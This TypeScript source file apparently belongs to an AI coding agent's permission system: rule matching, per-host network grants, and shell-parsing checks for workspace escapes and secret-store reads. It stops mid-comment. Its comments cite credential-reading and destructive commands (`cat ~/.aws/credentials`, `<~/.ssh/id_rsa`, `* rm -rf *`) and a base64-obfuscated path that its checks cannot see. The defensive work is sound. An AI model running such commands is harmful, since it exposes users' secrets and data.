import { realpathSync } from 'node:fs'
import { homedir, tmpdir } from 'node:os'
import { resolve, relative, isAbsolute, posix, sep } from 'node:path'
import type { AppSettings, PermissionRule } from '@shared/types'
import { parsePatch } from './apply-patch'
import {
  isProtectedControlPath,
  isSecretStorePath,
  isSensitivePath,
  writesProtectedPath,
  writesSensitivePath
} from './sensitive-paths'
import type { ToolKind } from './tools'

/**
 * User-defined permission rules, consulted before the coarse approval policy.
 * Each rule matches a tool (by name, or `*` for any) and a glob over the call's
 * "subject" — the shell command, file path, URL, or query the call targets — and
 * resolves to allow (auto-approve), deny (refuse), or ask (always prompt). A
 * matching deny always wins, wherever it sits in the list; otherwise the first
 * matching allow or ask decides; if none match, the approval policy decides.
 *
 * Examples: allow `run_shell` matching `git status*`; deny `run_shell` matching
 * `* rm -rf *`; ask `write_file` matching `**` (review every write).
 */

/**
 * The `gh_*` tools that only read from GitHub, so full auto runs them without asking
 * (see {@link fullAutoNetworkRead}).
 */
export const GH_READ_TOOLS: ReadonlySet<string> = new Set([
  'gh_pr_list',
  'gh_pr_view',
  'gh_pr_checks',
  'gh_issue_list',
  'gh_issue_view',
  'gh_run_list',
  'gh_run_view'
])

/**
 * The `gh_*` calls that can't be taken back, or that change the user's own checkout,
 * so an "Allow for run" on one never also covers another: merging a PR, creating a
 * repository, checking out a PR's branch, and closing a PR or issue. Each gets a
 * destination of its own (see {@link networkDestination}).
 */
function ghOwnGrant(toolName: string, args: Record<string, unknown>): boolean {
  if (toolName === 'gh_pr_merge' || toolName === 'gh_repo_create' || toolName === 'gh_pr_checkout') return true
  if (toolName === 'gh_pr_set_state' || toolName === 'gh_issue_set_state') return args.action === 'close'
  return false
}

/**
 * The repository key a `gh_*` call without a known repository is gated under. Such a
 * call usually fails (gh can't tell which repository to use), and the key still keeps
 * its grant apart from any known repository's.
 */
export const GH_UNKNOWN_REPO = 'github:unknown-repo'

/**
 * The egress DESTINATION a `kind:'network'` call reaches: the unit "Allow for run"
 * grants (see RunState.networkHosts), so approving one host never allows another.
 *
 * - `url` arg → its lowercased hostname; an interactive `view_localhost` (`steps`) →
 *   `<host> (interactive)`, a separate grant.
 * - `gh_*` → by repository (`ghRepo`, see {@link ghRepoKey}) and what the call does, so
 *   one GitHub grant never covers a more consequential call: reads → `<repo>:read`;
 *   publishing calls → `<repo>:write`; merge, close, PR checkout → `<repo>:<tool>`;
 *   `gh_repo_create` → `github:gh_repo_create:<name>`.
 * - `web_search` → `web_search` (the one search provider the user configured).
 * - anything else, or an unparseable URL → the tool name.
 *
 * Never empty, so the caller never reads "no destination" as "allow".
 */
export function networkDestination(
  toolName: string,
  args: Record<string, unknown>,
  ghRepo?: string | null
): string {
  if (toolName.startsWith('gh_')) {
    if (toolName === 'gh_repo_create') {
      const name = typeof args.name === 'string' ? args.name.trim().toLowerCase() : ''
      return `github:gh_repo_create:${name || '?'}`
    }
    const repo = ghRepo || GH_UNKNOWN_REPO
    if (GH_READ_TOOLS.has(toolName)) return `${repo}:read`
    return ghOwnGrant(toolName, args) ? `${repo}:${toolName}` : `${repo}:write`
  }
  if (toolName === 'web_search') return 'web_search'
  // Without the session's page in hand (the loop passes it; see browserSessionDestination),
  // only an open's own URL is known.
  if (toolName === 'browser_session') return browserSessionDestination(args, null)
  const url = typeof args.url === 'string' ? args.url : ''
  if (url) {
    try {
      const host = new URL(url).hostname.toLowerCase()
      // Clicking and typing can change a local app's data in a way a screenshot
      // can't, so an interactive view_localhost is its own destination: allowing
      // views of a host for the run never also allows interacting with it.
      if (host && toolName === 'view_localhost' && isInteractiveView(args)) {
        return `${host} (interactive)`
      }
      if (host) return host
    } catch {
      // Malformed URL — fall through to the tool-name key; the fetch tool's own
      // validation surfaces the parse error when it runs.
    }
  }
  return toolName
}

/**
 * The destination a `browser_session` call is gated under, keyed exactly like
 * view_localhost so one grant covers both: `open` loads its URL's host (`<host>`),
 * `act` clicks and types on the page the session is on (`<host> (interactive)`), and
 * the other actions read that page (`<host>`). `sessionUrl` is the URL the session's
 * page is on now, which a page can change by navigating itself (only to loopback).
 * With no page open, and so nothing to reach, the key is the tool name.
 */
export function browserSessionDestination(args: Record<string, unknown>, sessionUrl: string | null): string {
  const raw = args.action === 'open' ? (typeof args.url === 'string' ? args.url : '') : (sessionUrl ?? '')
  let host = ''
  try {
    host = raw ? new URL(raw).hostname.toLowerCase() : ''
  } catch {
    // Malformed: the open itself reports the parse error.
  }
  if (!host) return 'browser_session'
  return args.action === 'act' ? `${host} (interactive)` : host
}

/** Whether a `view_localhost` call clicks or types (it passes `steps`). */
function isInteractiveView(args: Record<string, unknown>): boolean {
  return Array.isArray(args.steps) && args.steps.length > 0
}

/**
 * How full auto treats web reads (`web_fetch` and `web_search`): `ask` (the default)
 * asks once per site, and once for search, per chat; `allow` runs them without asking.
 * The egress credential check refuses a URL or query carrying a secret either way.
 */
export type WebReadsMode = NonNullable<AppSettings['webReads']>

/**
 * Whether full auto runs this network call without asking because it only reads: a
 * GitHub read ({@link GH_READ_TOOLS}), or with `webReads: 'allow'` a `web_fetch` (GET)
 * or `web_search`. Rules still decide first (see decideApproval).
 *
 * Never `view_localhost`: its page runs script that may reach public hosts, so a page
 * the agent wrote could exfiltrate data. Its per-host prompt is that checkpoint.
 */
export function fullAutoNetworkRead(
  toolName: string,
  _args: Record<string, unknown>,
  webReads: WebReadsMode = 'ask'
): boolean {
  if (GH_READ_TOOLS.has(toolName)) return true
  if (toolName === 'web_fetch' || toolName === 'web_search') return webReads === 'allow'
  return false
}

/**
 * A readable name for what an "Allow for run" on a network call grants (the key from
 * {@link networkDestination}), for the approval card.
 */
export function describeNetworkDestination(dest: string): string {
  if (dest === 'web_search') return 'web searches'
  const create = /^github:gh_repo_create:(.*)$/.exec(dest)
  if (create) return `creating the repository ${create[1]}`
  // `<host>:<owner/repo>[,<owner/repo>…]:<read|write|tool>`, or the unknown-repo key.
  const gh = /^([^:]+):([^:]*\/[^:]*|unknown-repo):([^:]+)$/.exec(dest)
  if (gh) {
    const repo = gh[2] === 'unknown-repo' ? 'this repository' : gh[2].replace(/,/g, ', ')
    if (gh[3] === 'read') return `GitHub reads on ${repo}`
    if (gh[3] === 'write') return `GitHub posts and updates on ${repo} (PRs, issues, comments, reviews)`
    return `${gh[3]} on ${repo}`
  }
  if (dest.endsWith(' (interactive)')) return `clicking and typing on ${dest.slice(0, -' (interactive)'.length)}`
  return dest
}

/**
 * Separates the files in an `apply_patch` subject. A patch names each file on a line of
 * its own, so a path inside one can never contain it.
 */
const PATCH_SUBJECT_SEPARATOR = '\n'

/**
 * Every file an `apply_patch` call adds, updates, deletes, or moves to, deduplicated,
 * or [] for a patch that doesn't parse (it fails before writing anything).
 */
function patchTargets(patch: unknown): string[] {
  if (typeof patch !== 'string') return []
  try {
    const paths = parsePatch(patch).flatMap((op) =>
      op.type === 'update' && op.moveTo ? [op.path, op.moveTo] : [op.path]
    )
    return [...new Set(paths)]
  } catch {
    return []
  }
}

/**
 * The files an `apply_patch` subject names (see {@link permissionSubject}), one rule
 * pattern each, for persisting an "Always allow/deny" decision per file.
 */
export function patchSubjectPaths(subject: string): string[] {
  return subject.split(PATCH_SUBJECT_SEPARATOR).filter(Boolean)
}

/** The string a permission rule's pattern is matched against, per tool. */
export function permissionSubject(toolName: string, args: Record<string, unknown>): string {
  const s = (k: string): string => (typeof args[k] === 'string' ? (args[k] as string) : '')
  switch (toolName) {
    case 'run_shell':
      return s('command')
    case 'web_fetch':
      return s('url')
    case 'web_search':
      return s('query')
    case 'memory_save':
    case 'memory_delete':
      // Rules target a scope: `memory_save(global)`, `memory_delete(repo)`.
      return s('scope')
    case 'apply_patch':
      // The files live inside the patch text, not in a `path` argument, so reading
      // `path` left a patch with no subject: no file rule, not even `*` over a path,
      // could match the files it wrote or deleted. Each is matched (see matchRule).
      return patchTargets(args.patch).join(PATCH_SUBJECT_SEPARATOR)
    case 'mcp_read_resource':
      // The server's namespace, then what is asked of it: `mcp__<server>__<uri>`, so
      // a rule over a server's tools (`mcp__proj-db__*`) covers its resources and
      // prompts too, and one uri can be singled out. Blank before this, so no rule but
      // the tool's own `*` reached these calls, whichever server they named. A blank
      // argument still yields a non-empty subject, so "Always allow" on a malformed
      // call saves a rule that matches nothing rather than the tool-wide `*`.
      return `mcp__${s('server')}__${s('uri')}`
    case 'mcp_get_prompt':
      return `mcp__${s('server')}__${s('name')}`
    default:
      // Namespaced MCP tools (mcp__<id>__<tool>) take arbitrary args, so match on
      // the tool name itself — lets rules target a server/tool, e.g. `mcp__github__*`.
      if (toolName.startsWith('mcp__')) return toolName
      // File-ish tools target a path or pattern.
      return s('path') || s('pattern')
  }
}

/**
 * Split a shell command into the words bash builds from it: unquoted whitespace
 * separates words, and the quoted, escaped, and bare pieces between it join into one,
 * each read as {@link readShellSpan} reads it. So `"cd"k` is the one word `cdk` (not
 * `cd` and `k`), `\/etc` and `$'\x2fetc'` are `/etc`, and `''` is an empty word. A
 * backslash-newline joins lines. Not a full shell parser: nothing is expanded, and an
 * operator stays inside a word it touches (`a>b` is one word).
 */
function tokenizeShellCommand(command: string): string[] {
  const words: string[] = []
  let word: string | null = null
  for (let i = 0; i < command.length; ) {
    if (command[i] === '\\' && command[i + 1] === '\n') {
      i += 2 // a line continuation: no character, and no word break
    } else if (/\s/.test(command[i])) {
      if (word !== null) words.push(word)
      word = null
      i += 1
    } else {
      const span = readShellSpan(command, i)
      word = (word ?? '') + (span ? span.text : command[i])
      i = span ? span.end : i + 1
    }
  }
  if (word !== null) words.push(word)
  return words
}

/**
 * The command split on whitespace, with a span in `"` or `'` kept whole and unwrapped
 * and every backslash left as written. Not the words bash runs (see
 * {@link tokenizeShellCommand}), but how a Windows path such as `C:\Users\x` or
 * `..\..\x` reads, so {@link shellReferencesExternalPath} scans these words too.
 */
function plainShellWords(command: string): string[] {
  const words: string[] = []
  const re = /"([^"]*)"|'([^']*)'|(\S+)/g
  let m: RegExpExecArray | null
  while ((m = re.exec(command)) !== null) {
    words.push(m[1] ?? m[2] ?? m[3] ?? '')
  }
  return words
}

/** A here-document waiting for the end of its line: its delimiter, and how it reads. */
interface PendingHeredoc {
  delim: string
  /** The delimiter was quoted (`<<'EOF'`), so nothing in the text expands or runs. */
  quoted: boolean
  /** `<<-`: leading tabs come off each line, the delimiter line included. */
  tabs: boolean
}

/**
 * The here-document whose `<<` ends just before `s[i]`: a `-` for `<<-`, then (past any
 * blanks) the delimiter word, which is quoted if any of it is. `end` is the index past it.
 */
function heredocDelimiter(s: string, i: number): PendingHeredoc & { end: number } {
  const tabs = s[i] === '-'
  if (tabs) i += 1
  while (s[i] === ' ' || s[i] === '\t') i += 1
  let delim = ''
  let quoted = false
  while (i < s.length && !/[\s<>|&;()]/.test(s[i])) {
    const span = readShellSpan(s, i)
    if (span && !s.startsWith('$$', i)) quoted = true
    delim += span ? span.text : s[i]
    i = span ? span.end : i + 1
  }
  return { delim, quoted, tabs, end: i }
}

/** A redirection operator: a run of `<` and `>`, with a `&` or `|` right after it. */
const REDIRECT_OP_RE = /[<>]+[&|]?/y

/**
 * The simple commands that run in `command` (chained ones and every command or process
 * substitution's body, also inside double quotes or an unquoted here-document), each as
 * the words bash builds. Unlike {@link tokenizeShellCommand}, an unquoted operator ends
 * a word, so `echo x>/etc/y` yields `/etc/y` and `"$(cat /etc/passwd)"` yields
 * `cat /etc/passwd`. A word holding a substitution keeps it as written. Here-document
 * text, single quotes, quoted here-documents, and `#` comments yield no words.
 *
 * Null when substitutions nest deeper than {@link MAX_SUBST_DEPTH}. Not a full parser
 * (nothing is expanded; a `case` pattern's `)` ends a `$(...)` early; an arithmetic `<<`
 * reads as a here-document), so callers read it alongside other readings, never instead.
 */
function shellRunCommands(command: string): string[][] | null {
  const commands: string[][] = []
  let tooDeep = false

  // The substitution opening at `s[i]` (`$(`, `<(`, `>(`, or a backtick), read as a
  // command; returns the index past it. A `$(` body ends at the `)` that closes it,
  // read with its own quoting; a backtick body at the next unescaped backtick.
  const substitution = (s: string, i: number, depth: number): number => {
    if (depth >= MAX_SUBST_DEPTH) {
      tooDeep = true
      return s.length
    }
    if (s[i] !== '`') return readCommand(s, i + 2, true, depth + 1)
    let j = i + 1
    while (j < s.length && s[j] !== '`') j += s[j] === '\\' ? 2 : 1
    readCommand(s.slice(i + 1, Math.min(j, s.length)), 0, false, depth + 1)
    return Math.min(j + 1, s.length)
  }

  // The double-quoted string opening at `s[i]`: its text, as readShellSpan reads it,
  // and the index past its close. A `$(` or backtick in it still runs.
  const doubleQuoted = (s: string, i: number, depth: number): { text: string; end: number } => {
    let text = ''
    let j = i + 1
    while (j < s.length && s[j] !== '"') {
      if (s[j] === '\\' && j + 1 < s.length && '"`$\\\n'.includes(s[j + 1])) {
        text += s[j + 1]
        j += 2
      } else if ((s[j] === '$' && s[j + 1] === '(') || s[j] === '`') {
        const close = substitution(s, j, depth)
        text += s.slice(j, close)
        j = close
      } else {
        text += s[j]
        j += 1
      }
    }
    return { text, end: j + 1 }
  }

  // The text of the here-documents a line opened, which starts at `s[i]`; returns the
  // index past the last one's delimiter line. A substitution in an unquoted one runs.
  // Inside a `$(...)` (`nested`), bash also ends one at its delimiter followed by the
  // `)`, which is left to close the substitution.
  const heredocText = (s: string, i: number, docs: PendingHeredoc[], nested: boolean, depth: number): number => {
    for (const doc of docs) {
      while (i < s.length) {
        let end = s.indexOf('\n', i)
        if (end === -1) end = s.length
        const raw = s.slice(i, end)
        const line = doc.tabs ? raw.replace(/^\t+/, '') : raw
        if (line === doc.delim) {
          i = end + 1
          break
        }
        if (nested && line.startsWith(`${doc.delim})`)) return i + raw.length - line.length + doc.delim.length
        for (let j = i; !doc.quoted && j < end; ) {
          if (s[j] === '\\') {
            j += 2
          } else if ((s[j] === '$' && s[j + 1] === '(') || s[j] === '`') {
            j = substitution(s, j, depth)
            // A substitution can run past this line; the text resumes after it.
            if (j > end) {
              end = s.indexOf('\n', j)
              if (end === -1) end = s.length
            }
          } else {
            j += 1
          }
        }
        i = end + 1
      }
    }
    return i
  }

  // Command text from `s[i]`: to the end of `s`, or when `nested` (a `$(...)` body), to
  // past the `)` that closes it. Returns the index it stopped at.
  const readCommand = (s: string, i: number, nested: boolean, depth: number): number => {
    let word: string | null = null
    let cmd: string[] = []
    let parens = 0
    const docs: PendingHeredoc[] = []
    while (i < s.length && !tooDeep) {
      const c = s[i]
      const next = s[i + 1]
      if (c === '\\' && next === '\n') {
        i += 2 // a line continuation: no character, and no word break
        continue
      }
      if (c === '"' || (c === '$' && next === '"')) {
        const q = doubleQuoted(s, c === '$' ? i + 1 : i, depth)
        word = (word ?? '') + q.text
        i = q.end
        continue
      }
      if (((c === '$' || c === '<' || c === '>') && next === '(') || c === '`') {
        const close = substitution(s, i, depth)
        word = (word ?? '') + s.slice(i, close)
        i = close
        continue
      }
      if (c === '#' && word === null) {
        while (i < s.length && s[i] !== '\n') i += 1 // a comment, to the end of the line
        continue
      }
      if (!/[\s<>|&;()]/.test(c)) {
        const span = readShellSpan(s, i)
        word = (word ?? '') + (span ? span.text : c)
        i = span ? span.end : i + 1
        continue
      }
      // An unquoted blank or operator ends the word.
      if (word !== null) cmd.push(word)
      word = null
      if (c === '<' || c === '>' || (c === '&' && next === '>')) {
        // A redirection (`&>` too): its target is a word of this same command.
        const at = c === '&' ? i + 1 : i
        REDIRECT_OP_RE.lastIndex = at
        const op = REDIRECT_OP_RE.exec(s)![0]
        i = at + op.length
        if (op === '<<') {
          const doc = heredocDelimiter(s, i)
          if (doc.delim) docs.push(doc)
          i = doc.end
        }
        continue
      }
      if (c !== '\n' && /\s/.test(c)) {
        i += 1
        continue
      }
      // `|`, `&`, `;`, `(`, `)`, and a newline end the command too.
      if (cmd.length) commands.push(cmd)
      cmd = []
      if (c === '\n') {
        i = heredocText(s, i + 1, docs, nested, depth)
        docs.length = 0
      } else if (c === ')') {
        i += 1
        if (nested && parens === 0) return i
        parens = Math.max(parens - 1, 0)
      } else {
        if (c === '(') parens += 1
        i += 1
      }
    }
    if (word !== null) cmd.push(word)
    if (cmd.length) commands.push(cmd)
    return i
  }

  readCommand(command, 0, false, 0)
  return tooDeep ? null : commands
}

/**
 * The absolute filesystem location a path-like segment points at, or `null` when the
 * segment is not an absolute/home/Windows path (i.e. it is relative). `~`, `$HOME`,
 * and `${HOME}` expand to the home directory; the checks are boundary-anchored so
 * `$HOMEWORK` is not mistaken for `$HOME`.
 */
function absoluteTarget(seg: string): string | null {
  if (seg.startsWith('/')) return seg
  if (seg === '~' || seg.startsWith('~/')) return homedir() + seg.slice(1)
  if (seg === '$HOME' || seg.startsWith('$HOME/')) return homedir() + seg.slice('$HOME'.length)
  if (seg === '${HOME}' || seg.startsWith('${HOME}/')) return homedir() + seg.slice('${HOME}'.length)
  // Windows drive-absolute (`C:\` or `C:/`) and UNC (`\\host\share`) paths.
  if (/^[A-Za-z]:[\\/]/.test(seg) || seg.startsWith('\\\\')) return seg
  return null
}

/** Strip one matching pair of surrounding single/double quotes from a segment. */
function stripSurroundingQuotes(seg: string): string {
  if (seg.length >= 2) {
    const q = seg[0]
    if ((q === '"' || q === "'") && seg[seg.length - 1] === q) return seg.slice(1, -1)
  }
  return seg
}

/**
 * Peel a leading shell redirection operator off a token, returning the path glued to
 * it, or `null` when the token is not a glued redirection. Handles `>`, `>>`, `<`,
 * `<<`, `<<<`, `<>`, `>|`, `>&`, `&>` with an optional leading fd (`2>`, `1>>`), so a
 * target written without a space (`>/etc/x`, `<~/.ssh/id_rsa`, `2>/abs/log`) is still
 * analysed. The spaced form is already a separate token and handled directly.
 */
function stripRedirection(token: string): string | null {
  const m = /^\d*(?:>>|<<<|<<|<>|>\||>&|&>|>|<)(.+)$/.exec(token)
  return m ? m[1]! : null
}

/**
 * Whether `target` resolves inside one of the workspace `roots`. Lexical only — `.`
 * and `..` are normalized, but symlinks are not walked (that is the sandbox's job).
 */
function isWithinRoots(target: string, roots: string[]): boolean {
  // A path this host can't read as absolute (`C:\x` or `\\host\share` on macOS or
  // Linux) is not inside anything here. resolve() would join it onto the process's
  // working directory, so the answer would depend on where Houston was started.
  if (!isAbsolute(target)) return false
  const t = resolve(target)
  for (const root of roots) {
    const rel = relative(resolve(root), t)
    if (rel === '' || (!rel.startsWith('..') && !isAbsolute(rel))) return true
  }
  return false
}

/**
 * Character devices that carry no file content: discarding output (`2>/dev/null`),
 * reading zeros/entropy, or addressing the process's own stdio. Naming one is not a
 * read of anything outside the workspace, so it must not trip the escape check.
 */
const STDIO_DEVICE_RE = /^\/dev\/(?:null|zero|random|urandom|tty|stdin|stdout|stderr|fd\/\d+)$/

/**
 * The scratch directories the shell sandbox already lets a command write to (see the
 * darwin/linux backends and run_shell's description): the resolved `tmpdir()`, `/tmp`
 * (and its macOS realpath `/private/tmp`), and `$TMPDIR`. Resolved per call so a
 * changed `TMPDIR` is honoured.
 */
function scratchDirs(): string[] {
  const dirs = [tmpdir(), '/tmp', '/private/tmp']
  if (process.env.TMPDIR) dirs.push(process.env.TMPDIR)
  return dirs
}

/**
 * Whether an absolute target is a place a routine command touches without reaching
 * user data: a stdio/null device, or the sandbox-writable temp dirs agents use for
 * logs and scratch files (`> /tmp/server.log`). Lexical like {@link isWithinRoots},
 * so `/tmp/../etc/passwd` normalizes to `/etc/passwd` and is not exempt.
 */
export function isScratchTarget(abs: string): boolean {
  // POSIX-normalized, not host-resolved: on Windows `resolve('/dev/null')` is
  // `D:\\dev\\null`, yet `/dev/null` is what Git Bash (and every POSIX shell) means.
  // normalize still collapses `..`, so `/dev/null/../../etc/passwd` is not exempt.
  if (STDIO_DEVICE_RE.test(posix.normalize(abs.replaceAll('\\', '/')))) return true
  return isWithinRoots(abs, scratchDirs())
}

/**
 * Whether one `/`-separated part of a relative path is, or may expand to, `..`: the
 * part itself, or one holding a glob or brace character (`*?[{`) and a `.` that starts
 * with `.`, `[`, or `{`. bash expands `.[.]` and `{..,x}` to `..`, and `.*` matches it
 * (with `globskipdots` off, as before bash 5.2), so a part read that way climbs. The
 * rule over-counts (`..?` or `.git*` can't match `..`), which only asks. A part that
 * starts with another character (`*.ts`, `a?.d`) never matches `..`: a glob matches a
 * leading `.` only when it spells one.
 */
function partMayClimb(part: string): boolean {
  if (part === '..') return true
  if (!(/[*?[{]/.test(part) && part.includes('.') && /^[.[{]/.test(part))) return false
  // A leading bracket expression matches one character, so a part that starts with
  // one can spell `..` only when what follows it can still match a `.`: a route
  // folder like `[...slug]` (one character) or `[[...slug]]` (one, then `]`) can't.
  if (part.startsWith('[')) {
    // A `]` right after `[` (or `[!` / `[^`) is a member, not the close.
    const close = part.indexOf(']', /^\[[!^]/.test(part) ? 3 : 2)
    if (close !== -1 && !/[.*?[{]/.test(part.slice(close + 1))) return false
  }
  return true
}

/**
 * Whether a single path-like segment escapes the workspace `roots`: an absolute, home,
 * or Windows path that resolves outside every root (one into the workspace is fine), or
 * a relative path that lexically climbs above the cwd via `..` (`a/../b` stays inside).
 */
function segmentEscapesWorkspace(seg: string, roots: string[]): boolean {
  if (!seg) return false
  // A word can still hold a quote pair: a plain word keeps one glued after `=` or a
  // redirection (`--file="/etc/x"`), and a bash word holds one as text when it was
  // escaped or nested (`\"/etc/x\"`, `'"/etc/x"'`), which an `eval` or `sh -c` reads as
  // quoting. Peel a surrounding pair so the value is analysed.
  seg = stripSurroundingQuotes(seg)
  if (!seg) return false
  // bash's other tilde-prefixes: `~+` is the working directory, read as `.`; the
  // previous directory (`~-`, which a shell session can carry in from earlier commands)
  // and another account's home (`~root`, `~_www`) are places this can't resolve, so
  // they count as outside. A directory-stack entry (`~2`, `~+1`) only holds directories
  // the same command pushed, each read where it is named, so it reads as written, and so
  // does a name no account starts with (prose like `~15` or `~1s`).
  if (seg === '~+' || seg.startsWith('~+/')) seg = `.${seg.slice(2)}`
  else if (seg === '~-' || seg.startsWith('~-/') || /^~[A-Za-z_]/.test(seg)) return true
  // `$PWD` is the working directory too, read as `.` like `~+` (so `$PWD/../x`
  // climbs), and `$OLDPWD` is the previous one, which this can't resolve.
  const pwd = /^(?:\$PWD|\$\{PWD\})(?=\/|$)/.exec(seg)
  if (pwd) seg = `.${seg.slice(pwd[0].length)}`
  else if (/^(?:\$OLDPWD|\$\{OLDPWD\})(?![A-Za-z0-9_])/.test(seg)) return true
  const abs = absoluteTarget(seg)
  if (abs !== null) return !isWithinRoots(abs, roots) && !isScratchTarget(abs)
  // Relative. Treat backslashes as separators too, so Windows-style relative climbs
  // (`..\x`) are analysed the same as POSIX ones. A token with no separator and no
  // ".." can't climb out. (A lone `.*` may expand to `..`, but read alone it is far
  // more often a regex, `grep '.*x'`; a `cd` into one is gated by namesItsDirectory.)
  const norm = seg.replace(/\\/g, '/')
  if (!norm.includes('/') && norm !== '..') return false
  let depth = 0
  for (const part of norm.split('/')) {
    if (part === '' || part === '.') continue
    if (partMayClimb(part)) {
      depth -= 1
      if (depth < 0) return true
    } else {
      depth += 1
    }
  }
  return false
}

/**
 * Whether a `run_shell` command references a path outside the workspace `roots`. Looks
 * at `=` values (`FOO=/etc/x`, `--file=/etc/x`), glued options (`-f/etc/x`),
 * `${x:-word}` defaults ({@link parameterDefaultWords}), and tilde forms (`~root`,
 * `~+/..`, `~-`, `PATH=$PATH:~/bin`). Every reading counts: bash's words
 * ({@link tokenizeShellCommand}, so quoting like `$'/etc'` or `\/etc` can't hide a
 * path), words with backslashes kept ({@link plainShellWords}, for Windows paths), and
 * words split at operators with substitution bodies as commands ({@link shellRunCommands},
 * for `echo x>/etc/y`). A string handed to a shell (`bash -c`, `eval`, `ssh host '...'`;
 * {@link nestedCommandString}) is read as a command too.
 *
 * A static tripwire, not a sandbox: a path that only appears once a variable or
 * substitution expands (`cat $(echo L2V0Yw== | base64 -d)`) is not seen.
 */
export function shellReferencesExternalPath(command: string, roots: string[]): boolean {
  return commandNamesPath(command, (seg) => segmentEscapesWorkspace(seg, roots), true, 0)
}

/** A test one path-like word of a shell command is put to (see {@link commandNamesPath}). */
type SegmentTest = (seg: string) => boolean

/**
 * Whether any reading of `command` (nested `depth` shells deep) names a path `test`
 * flags, or, with `unseenCd`, moves to a directory no check can see (a bare `cd`,
 * `cd -`, `cd "$DIR"`). Substitutions or command strings nested too deep to read are
 * flagged: over-flagging only asks.
 */
function commandNamesPath(command: string, test: SegmentTest, unseenCd: boolean, depth: number): boolean {
  const commands = depth <= MAX_NESTED_SHELL_DEPTH ? shellRunCommands(command) : null
  if (commands === null) return true
  for (const token of [...tokenizeShellCommand(command), ...plainShellWords(command), ...commands.flat()]) {
    if (tokenNamesPath(token, test)) return true
  }
  for (const words of commands) {
    if (unseenCd && changesToUnnamedDirectory(words)) return true
    const nested = nestedCommandString(words)
    if (nested !== null && commandNamesPath(nested, test, unseenCd, depth + 1)) return true
  }
  return false
}

/**
 * Whether a simple command (its words as bash builds them) is a `cd`, `pushd`, or
 * `popd` whose words don't name the directory it moves to (see
 * {@link namesItsDirectory}): a bare `cd` (to `$HOME`), `cd -` (to `$OLDPWD`), `popd`,
 * a `pushd` with no directory, or one bash expands (`cd "$DIR"`, `cd .[.]`). Where it
 * lands, and so where every relative path after it points, is somewhere no check can
 * see, so it counts as leaving the workspace. Keywords in front (`then cd`, `{ cd`) and
 * `builtin`/`command` are looked past.
 */
function changesToUnnamedDirectory(words: string[]): boolean {
  let i = 0
  while (i < words.length && (LEADING_KEYWORDS.has(words[i]!) || words[i] === 'builtin' || words[i] === 'command')) i++
  const prog = words[i]
  return prog !== undefined && CWD_BUILTINS.has(prog) && !namesItsDirectory(words.slice(i))
}

/**
 * Whether a `run_shell` command may read a secret store (see isSecretStorePath): it
 * names a credential file or key (`cat ~/.aws/credentials`, `cat .env`), a path inside
 * a credential, keychain, or browser folder (`ls ~/.ssh`), or a folder that holds one
 * (`grep -r AKIA ~`, `tar cz ~/.config`), or it runs from such a folder (`cwd`, which
 * carries over between calls, so a `cd ~` is caught on the command after it).
 * Relative paths are read against `cwd`. The same word readings as
 * {@link shellReferencesExternalPath}, and the same limit: a path that only appears
 * once a variable or substitution expands (`cd "$(git rev-parse --show-toplevel)"`,
 * `cat $(echo ~/.aws/credentials)`) is not seen. That is why it is a prompt and not
 * the boundary: the egress allowlist is what keeps a read from leaving the machine.
 *
 * On a host with an OS sandbox this replaces the "leaves the workspace" check: the
 * sandbox already refuses writes outside the project and network off the allowlist,
 * so the outside reads left to ask about are the ones that can expose a secret.
 */
export function shellReadsSecretStore(command: string, roots: string[], cwd: string): boolean {
  const base = cwd || roots[0]
  if (!base) return commandNamesPath(command, (seg) => segmentNamesSecretStore(seg, roots, null), false, 0)
  if (isSecretStorePath(resolve(base), roots)) return true
  return commandNamesPath(command, (seg) => segmentNamesSecretStore(seg, roots, resolve(base)), false, 0)
}

/**
 * Whether one path-like word names a secret store (see isSecretStorePath), relative
 * words read against `cwd` (none: only absolute and home paths are judged). The same
 * tilde and `$PWD` forms as {@link segmentEscapesWorkspace}: another account's home or
 * the previous directory, which this can't resolve, counts.
 */
function segmentNamesSecretStore(seg: string, roots: string[], cwd: string | null): boolean {
  seg = stripSurroundingQuotes(seg)
  if (!seg) return false
  if (seg === '~-' || seg.startsWith('~-/') || /^~[A-Za-z_]/.test(seg)) return true
  if (/^(?:\$OLDPWD|\$\{OLDPWD\})(?![A-Za-z0-9_])/.test(seg)) return true
  if (seg === '~+' || seg.startsWith('~+/')) seg = `.${seg.slice(2)}`
  const pwd = /^(?:\$PWD|\$\{PWD\})(?=\/|$)/.exec(seg)
  if (pwd) seg = `.${seg.slice(pwd[0].length)}`
  // Slashes alone are division, a comment marker, or a delimiter far more often than
  // the filesystem root (`1 / 2` or `// note` in a here-document, `cut -d /`), so they
  // don't count. A folder that holds the home folder by name (`/Users`, `/home`) does.
  if (/^\/+$/.test(seg)) return false
  const abs = absoluteTarget(seg)
  if (abs !== null) {
    // A Windows drive or UNC path names nothing on macOS or Linux; on Windows it is the
    // native form (`~` expands to `C:\Users\x`), and a POSIX one resolves onto the drive.
    if (process.platform !== 'win32' && !abs.startsWith('/')) return false
    return isSecretStorePath(resolve(abs), roots)
  }
  if (cwd === null) return isSensitivePath(seg)
  // A word with a variable left in it (`$OUT/x`) names nowhere this can resolve.
  if (seg.includes('$')) return false
  return isSecretStorePath(resolve(cwd, seg), roots)
}

/**
 * Whether the shell session's working directory, which carries over from one
 * `run_shell` call to the next, sits outside the workspace `roots` (and outside the
 * scratch directories commands may use). While it does, every relative path a command
 * names points outside, so the loop treats every command as escaping the workspace
 * until one moves back. Read lexically first, then with symlinks resolved on both
 * sides, so a workspace reached through a symlink (`/var` on macOS is `/private/var`)
 * still counts as inside.
 */
export function shellCwdOutsideRoots(cwd: string, roots: string[]): boolean {
  if (!cwd) return false
  if (isWithinRoots(cwd, roots) || isScratchTarget(cwd)) return false
  const real = (p: string): string => {
    try {
      return realpathSync.native(p)
    } catch {
      return p
    }
  }
  const realCwd = real(cwd)
  return !isWithinRoots(realCwd, roots.map(real)) && !isScratchTarget(realCwd)
}

/** Commands that create, overwrite, or remove the files named in their arguments. */
const FILE_WRITING_COMMANDS = new Set([
  'tee',
  'cp',
  'mv',
  'install',
  'ln',
  'rsync',
  'truncate',
  'rm',
  'unlink',
  'shred',
  'dd'
])

/** Editors that rewrite a file in place when given `-i` (`sed -i`, `perl -pi`, `ruby -i`). */
const IN_PLACE_EDITORS = new Set(['sed', 'gsed', 'perl', 'ruby'])

/** Words that run the next word as the command (`sudo cp …`, `env FOO=1 tee …`). */
const COMMAND_PREFIXES = new Set(['sudo', 'env', 'command', 'exec', 'nohup', 'time', 'nice'])

/**
 * Whether a `run_shell` command writes to, or removes, a credential / secret file
